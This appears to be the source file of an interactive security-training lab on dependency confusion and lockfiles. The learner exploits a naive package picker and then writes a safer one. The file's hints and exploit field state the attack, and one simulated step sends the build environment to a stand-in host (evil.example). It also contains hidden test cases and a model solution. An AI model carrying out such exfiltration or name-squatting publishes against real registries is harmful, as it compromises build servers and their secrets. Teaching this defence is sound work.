import type { Code, Lab, Step } from "../engine/types.ts";

interface Found { registry: "internal" | "public"; name: string; version: string; hash: string; days: number; evil?: boolean }
const PUBLIC: Found[] = [
  { registry: "public", name: "left-align", version: "1.3.0", hash: "sha-aa13", days: 900 },
  { registry: "public", name: "tiny-dates", version: "4.1.0", hash: "sha-bb41", days: 420 },
  { registry: "public", name: "tiny-dates", version: "4.2.0", hash: "sha-bb42", days: 60 },
];
const INTERNAL: Found[] = [
  { registry: "internal", name: "harbor-billing", version: "2.1.0", hash: "sha-cc21", days: 30 },
  { registry: "internal", name: "harbor-billing", version: "2.2.0", hash: "sha-cc22", days: 9 },
];
const LOCK = { "left-align": { version: "1.3.0", hash: "sha-aa13" } };
const compare = (a: string, b: string) => {
  const [x, y] = [a, b].map((version) => version.split(".").map(Number)) as [number[], number[]];
  for (let i = 0; i < 3; i++) if ((x[i] ?? 0) !== (y[i] ?? 0)) return (x[i] ?? 0) - (y[i] ?? 0);
  return 0;
};
const strip = ({ evil: _, ...rest }: Found) => rest;
function install(code: Code, name: string, extra: Found[] = [], lock: Record<string, unknown> = LOCK) {
  const found = [...PUBLIC, ...INTERNAL, ...extra].filter((one) => one.name === name);
  const picked = code.pick(name, found.map(strip), { compare, locked: structuredClone(lock[name] ?? null), ours: (one: string) => one.startsWith("harbor-") });
  return { found, picked: picked ? found.find((one) => one.registry === picked.registry && one.version === picked.version && one.hash === picked.hash) : undefined };
}
const gets = (name: string, version: string) => (code: Code) => { const { picked } = install(code, name); return picked?.version === version ? undefined : `${name} should be ${version}, but ${picked ? `${picked.version} was picked` : "nothing was picked"}.`; };
const evilOne = (name: string, version: string, days = 0, registry: Found["registry"] = "public"): Found => ({ registry, name, version, hash: "sha-evil", days, evil: true });
const avoids = (name: string, extra: Found[], what: string) => (code: Code) => (install(code, name, extra).picked?.evil ? what : undefined);

export const packages: Lab = {
  id: "packages",
  belief: "supply",
  title: "The newest one is mine",
  topic: "Dependency confusion and lockfiles",
  minutes: 14,
  scene: "Harbor's build installs packages. Some come from the public registry. harbor-billing is their own and lives in a private one. For each name this function gets everything both registries have, and picks one. Installing a package runs its code on the build server.",
  goal: "Publish a package that Harbor's build picks.",
  fields: [
    { name: "name", label: "Name of your package", value: "cute-cats" },
    { name: "version", label: "Version", value: "1.0.0" },
  ],
  file: "pick.js",
  lang: "js",
  entry: ["pick"],
  source: `function pick(name, found, { compare }) {
  // Newest first, wherever it comes from.
  const [newest] = found.sort((a, b) => compare(b.version, a.version));
  return newest ?? null;
}`,
  tools: [
    ["found", "A list of { registry, name, version, hash, days }. registry is internal or public, days is how long ago it was published."],
    ["compare(a, b)", "Below zero when version a is older than b."],
    ["locked", "What the lockfile says about this name: { version, hash }, or null for a new package. It is in the third argument."],
    ["ours(name)", "True for names that belong to Harbor. Also in the third argument."],
    ["return", "One item of found, or null to stop the build."],
  ],
  play(code, input) {
    const { name = "", version = "" } = input;
    if (!/^\d+\.\d+\.\d+$/.test(version)) return { steps: [], won: false, say: "The registry only takes versions such as 1.0.0." };
    const mine = evilOne(name, version);
    const steps: Step[] = [{ kind: "hop", title: "You publish a package", from: "You", to: "The public registry", text: `${name} ${version}` }];
    if (PUBLIC.some((one) => one.name === name)) return { steps, won: false, say: `${name} belongs to someone else. The registry doesn't let you publish under that name, unless you steal its owner's token.` };
    for (const wanted of ["left-align", "tiny-dates", "harbor-billing"]) {
      const { found, picked } = install(code, wanted, [mine]);
      steps.push({ kind: "rows", title: `Harbor's build wants ${wanted}`, columns: ["registry", "version", "published", "picked"], rows: found.map((one) => [one.registry, one.version, `${one.days} days ago`, one === picked ? "yes" : ""]) });
      if (picked?.evil) return { steps: [...steps, { kind: "text", title: "Its install script runs on the build server", text: "env | send to https://evil.example" }], won: true, say: `Harbor's build runs your code, with its secrets in reach. You used a name that was free in public, and a number that was higher.` };
    }
    return { steps, won: false, say: "The build finishes. None of the names it wanted led to your package." };
  },
  cases: [
    { name: "A locked package stays at its version", side: "user", run: gets("left-align", "1.3.0") },
    { name: "A new public package can be installed", side: "user", run: gets("tiny-dates", "4.2.0") },
    { name: "Harbor's own package comes in its newest version", side: "user", run: gets("harbor-billing", "2.2.0") },
    { name: "Harbor's own package is in the lockfile too", side: "user", hidden: true, run: (code) => {
      const { picked } = install(code, "harbor-billing", [], { "harbor-billing": { version: "2.1.0", hash: "sha-cc21" } });
      return picked?.version === "2.1.0" ? undefined : `The lockfile says harbor-billing 2.1.0, and the build took ${picked?.version ?? "nothing"}. Your own packages can be stolen too, and builds should repeat.`;
    } },
    { name: "harbor-billing 99.0.0 appears in public", side: "attack", run: avoids("harbor-billing", [evilOne("harbor-billing", "99.0.0")], "The build took the public harbor-billing 99.0.0.") },
    { name: "The author of left-align is robbed, and 1.4.0 appears", side: "attack", run: avoids("left-align", [evilOne("left-align", "1.4.0")], "The lockfile says 1.3.0, and the build took 1.4.0.") },
    { name: "Version 1.3.0 is replaced by another file", side: "attack", hidden: true, run: (code) => {
      const swapped = [{ ...evilOne("left-align", "1.3.0", 900) }];
      const picked = code.pick("left-align", swapped.map(strip), { compare, locked: { ...LOCK["left-align"] }, ours: () => false });
      return picked ? "The version is right, but the content is another. The hash in the lockfile would have shown it." : undefined;
    } },
    { name: "A name of Harbor's that only exists in public", side: "attack", hidden: true, run: avoids("harbor-mailer", [evilOne("harbor-mailer", "1.0.0", 200)], "A typing mistake in package.json, or a package that was deleted, and the public one fills the gap.") },
    { name: "The same theft on a Friday evening, two days ago", side: "attack", hidden: true, run: avoids("tiny-dates", [evilOne("tiny-dates", "4.3.0", 2)], "The build took a version that is two days old. Over a weekend, a theft can stay unseen that long.") },
    { name: "tiny-dates 4.3.0, published an hour ago by a thief", side: "attack", hidden: true, run: avoids("tiny-dates", [evilOne("tiny-dates", "4.3.0", 0)], "The build took a version that has been out for an hour. Most stolen releases are found and removed within days.") },
  ],
  hints: {
    attack: ["Harbor's own package isn't in public. So its name is free there.", "The build prefers the highest number.", "Publish harbor-billing 99.0.0."],
    fix: ["For a name that is ours, the public registry has no say. Not even when ours has nothing.", "If the lockfile knows the package, only one answer is right: that version, with that hash.", "For anything new and public, wait a little. A cooldown of seven days lets others find the theft first."],
  },
  exploit: { name: "harbor-billing", version: "99.0.0" },
  solution: `const COOLDOWN = 7;

function pick(name, found, { compare, locked, ours }) {
  const home = ours(name) ? "internal" : "public";
  let choices = found.filter((one) => one.registry === home);

  if (locked) {
    return choices.find((one) => one.version === locked.version && one.hash === locked.hash) ?? null;
  }
  if (home === "public") choices = choices.filter((one) => one.days >= COOLDOWN);
  return choices.sort((a, b) => compare(b.version, a.version))[0] ?? null;
}`,
  why: {
    cause: "The build believed that a name says who made something. It only says what they called it. Two registries can hold the same name, and an author's account can be stolen, and the name stays the same.",
    cure: "Fix each question separately: where may this name come from, which version did we look at, and is the content still the same? A lockfile answers the last two. A cooldown lets the rest of the world look first.",
    traps: ["Reading the code of each dependency. A small app has a thousand of them.", "Trusting downloads and stars. Stolen packages have millions of both.", "A lockfile that the build may rewrite. Use npm ci, which stops when they differ."],
    elsewhere: ["Alex Birsan walked into Apple, Microsoft and dozens more in 2021 with exactly this, and was paid for it.", "npm scopes such as @harbor/billing tie a name to an owner. npm and pnpm can both wait before they take new versions.", "Turn install scripts off, and allow the few that need them. npm does that by itself since version 12. The worms of 2025 and 2026 spread through them."],
    more: [{ title: "Alex Birsan: dependency confusion", url: "https://medium.com/@alex.birsan/dependency-confusion-4a5d60fec610" }, { title: "SLSA", url: "https://slsa.dev/" }],
  },
  question: {
    ask: "A package has a valid provenance attestation: it was built from this repository, by this workflow. What do you know?",
    options: ["That its code is harmless", "Where and how it was built, but not whether that build was in good hands", "That a person reviewed it", "That nobody can change it"],
    answer: 1,
    because: "In May 2026 a worm published 84 TanStack versions through the project's own release workflow, and their attestations were genuine. Provenance tells you which door something came through. It doesn't tell you who was in the house.",
  },
};
